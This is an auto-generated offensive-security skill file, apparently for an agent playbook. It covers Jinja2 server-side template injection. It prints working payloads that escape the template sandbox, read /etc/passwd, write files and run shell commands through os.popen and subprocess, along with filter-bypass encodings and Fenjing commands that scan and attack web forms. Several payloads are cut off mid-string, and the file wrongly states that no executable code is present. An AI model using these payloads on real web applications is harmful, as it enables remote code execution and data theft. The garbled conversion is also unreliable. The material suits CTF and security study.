---
id: challenge-jinja2-ssti-d5a643
name: Jinja2 SSTI
description: If the Debug Extension is enabled, a debug tag will be available to dump the current context as well as the available filters and tests. This is useful to see what’s available to use in the template without setting up a debugger. Source: https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement
category: misc
triggers: [jinja2 ssti, encoding, unknown, jinja2, ssti]
tools: [python, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-f6d95b2cd798
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Jinja2 SSTI

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-f6d95b2cd798.json` (`TECH-68357EE78BBDDD99`)
**Source validation:** `imported`

## When to use

- Jinja2 SSTI
- encoding
- Unknown

## Steps

### 1. **Debug Statement**

If the Debug Extension is enabled, a debug tag will be available to dump the current context as well as the available filters and tests. This is useful to see what’s available to use in the template without setting up a debugger. Source: https://jinja.palletsprojects.com/en/2.11.x/templates/#debug-statement

**Expected:** {% raw %} {% debug %} {% endraw %}

### 2. Accessing Global Objects

For example, in the code render_template("hello.html", username=username, email=email) the objects username and email come from the non-sanboxed python env and will be accessible inside the sandboxed env.\ Moreover, there are other objects that will be always accessible from the sandboxed env, these are:

**Expected:** [] '' () dict config request

### 3. Recovering \

Then, from these objects we need to get to the class: in order to try to recover defined classes. This is because from this object we can call the subclasses method and access all the classes from the non-sandboxed python env. In order to access that object class, you need to access a class object and then access either base, mro()[-1] or .mro()[-1]. And then, after reaching this object class we call subclasses(). Check these examples:

**Expected:** # To access a class object [].__class__ ''.__class__ ()["__class__"] # You can also access attributes like this request["__class__"] config.__class__ dict #It's already a class # From a class to access the class "object". ## "dict" used as example from the previous list: dict.__base__ dict["__base__"] dict.mro()[-1] dict.__mro__[-1] (dict|attr("__mro__"))[-1] (dict|attr("\x5f\x5fmro\x5f\x5f"))[-1] # From the "object" class call __subclasses__() {{ dict.__base__.__subclasses__() }} {{ dict.mro()[

### 4. RCE Escaping

Having recovered and called subclasses we can now use those classes to read and write files and exec code. The call to subclasses has given us the opportunity to access hundreds of new functions, we will be happy just by accessing the file class to read/write files or any class with access to a class that allows to execute commands (like os). Read/Write remote file RCE To learn about more classes that you can use to escape you can check: {% content-ref url="../../generic-methodologies-and-resour

**Expected:** # ''.__class__.__mro__[1].__subclasses__()[40] = File class {{ ''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read() }} {{ ''.__class__.__mro__[1].__subclasses__()[40]('/var/www/html/myflaskapp/hello.txt', 'w').write('Hello here !') }} ... # The class 396 is the class {{''.__class__.mro()[1].__subclasses__()[396]('cat flag.txt',shell=True,stdout=-1).communicate()[0].strip()}} # Without '{{' and '}}' a # Calling os.popen without guessing the index of the class {% raw %} {% for x in (

### 5. Common bypasses

These bypass will allow us to access the attributes of the objects without using some chars.\ We have already seen some of these bypasses in the examples of the previous, but let sumarize them here: Return here for more options to access a global object Return here for more options to access the object class Read this to get RCE without the object class Avoiding HTML encoding By default Flask HTML encode all the inside a template for security reasons: The safe filter allows us to inject JavaScri

**Expected:** # Without quotes, _, [, ] ## Basic ones request.__class__ request["__class__"] request['\x5f\x5fclass\x5f\x5f'] request|attr("__class__") request|attr(["_"*2, "class", "_"*2]|join) # Join trick ## Using request object options request|attr(request.headers.c) #Send a header like "c: __class__" (any trick using get params can be used with headers also) request|attr(request.args.c) #Send a param like "?c=__class__ request|attr(request.query_string[2:16].decode() #Send a param like "?c=__class__ requ

### 6. Without several chars

Without {{ . [ ] }} _

**Expected:** {% raw %} {%with a=request|attr("application")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('ls${IFS}-l')|attr('read')()%}{%print(a)%}{%endwith%} {% endraw %}

### 7. Jinja Injection without **\**

From the global objects there is another way to get to RCE without using that class.\ If you manage to get to any function from those globals objects, you will be able to access globals.builtins and from there the RCE is very simple. You can find functions from the objects request, config and any other interesting global object you have access to with: Once you have found some functions you can recover the builtins with:

**Expected:** {{ request.__class__.__dict__ }} - application - _load_form_data - on_json_loading_failed {{ config.__class__.__dict__ }} - __init__ - from_envvar - from_pyfile - from_object - from_file - from_json - from_mapping - get_namespace - __repr__ # You can iterate through children objects to find more ... # Read file {{ request.__class__._load_form_data.__globals__.__builtins__.open("/etc/passwd").read() }} # RCE {{ config.__class__.from_envvar.__globals__.__builtins__.__import__("os").popen("ls").rea

### 8. Fuzzing WAF bypass

Fenjing https://github.com/Marven11/Fenjing is a tool that its specialized on CTFs but can be also useful to bruteforce invalid params on a real scenario. The tool just spray words and queries to detect filters, searching for bypasses, and also provide a interactive console. English-Chinese Google translation Documented artifact: webui: As the name suggests, web UI Default port 11451 scan: scan the entire website Extract all forms from the website based on the form element and attack them After the scan is successful, a simulated terminal will be provided or the given command will be executed. Example:python -m fenjing scan --url 'http://xxx/' crack: Attack a specific form You need to specify the form's url, action (GET or POST) and all fields (such as 'name') After a successful attack, a simulated terminal will also be provided or a given command will be executed. Example:python -m fenjing crack --url 'http://xxx/' --method GET --inputs name crack-path: attack a specific path Attack h

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
